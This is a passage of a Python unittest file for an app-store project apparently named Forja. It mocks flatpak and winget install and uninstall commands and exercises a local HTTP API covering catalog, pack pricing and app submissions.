        self.assertIn("org.mozilla.firefox", cmd)
        self.assertFalse(runner.call_args.kwargs.get("shell", False))
        with mock.patch.object(system_ops.shutil, "which", return_value="/usr/bin/flatpak"), \
             mock.patch.object(system_ops, "_flatpak_installed", return_value={"org.mozilla.firefox"}), \
             mock.patch.object(system_ops.subprocess, "run", return_value=fake) as runner2:
            res2 = system_ops.uninstall_app("flathub", "org.mozilla.firefox")
        self.assertTrue(res2["ok"])
        self.assertEqual(runner2.call_args.args[0][:3], ["flatpak", "uninstall", "--noninteractive"])
        with mock.patch.object(system_ops.shutil, "which", return_value="/usr/bin/winget"), \
             mock.patch.object(system_ops, "_winget_installed", return_value=False), \
             mock.patch.object(system_ops.os, "name", "nt"), \
             mock.patch.object(system_ops.sys, "platform", "win32"), \
             mock.patch.object(system_ops.subprocess, "run", return_value=fake) as runner3:
            res3 = system_ops.install_app("msstore", "9WZDNCRFHVN5", name="App de Microsoft Store")
        self.assertTrue(res3["ok"])
        cmd3 = runner3.call_args.args[0]
        self.assertEqual(cmd3[0], "winget")
        self.assertIn("--source", cmd3)
        self.assertIn("msstore", cmd3)
        self.assertIn("9WZDNCRFHVN5", cmd3)


class ForjaHttpTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="forja-http-"))
        patcher = mock.patch("forja.scanner.shutil.which", return_value=None)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.server = create_server("127.0.0.1", 0, self.tmp / "data")
        self.port = self.server.port
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def tearDown(self):
        self.server.shutdown()
        self.server.server_close()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def req(self, path, method="GET", body=None):
        raw = json.dumps(body).encode() if body is not None else None
        req = urllib.request.Request(f"http://127.0.0.1:{self.port}{path}", data=raw, method=method,
                                     headers={"Content-Type": "application/json", "Accept": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as resp:
            data = resp.read()
            if "application/json" in resp.headers.get("Content-Type", ""):
                return resp.status, json.loads(data.decode())
            return resp.status, data.decode()

    def test_health_static_catalog_pack_and_submission(self):
        status, health = self.req("/api/health")
        self.assertTrue(health["ok"])
        self.assertEqual(health["app_id"], "forja")
        status, html = self.req("/")
        self.assertIn("Forja", html)
        status, svg = self.req("/static/icon.svg")
        self.assertIn("<svg", svg)
        status, apps = self.req("/api/apps")
        self.assertEqual(apps["total"], 10)
        status, pack = self.req("/api/pack")
        self.assertEqual(pack["price_cents"], 14900)
        raw = make_zip({"README.md": "ok"})
        status, sub = self.req("/api/submissions", "POST", {
            "name": "App HTTP", "developer": "Dev", "category": "utilidad",
            "platforms": ["linux"], "price_cents": 2000,
            "package_name": "app-http.zip", "package_base64": base64.b64encode(raw).decode(),
        })
        self.assertEqual(status, 201)
        self.assertTrue(sub["published"])
        self.assertEqual(sub["fee_bps"], 400)
        self.assertEqual(sub["fee_cents"], 80)
        status, apps2 = self.req("/api/apps?q=App%20HTTP")
        self.assertEqual(apps2["total"], 1)
        status, subs = self.req("/api/submissions")
        self.assertGreaterEqual(len(subs["items"]), 1)
        status, local = self.req("/api/system?source=local")
        self.assertIn("items", local)
        self.assertIn("counts", local)


if __name__ == "__main__":
    unittest.main()
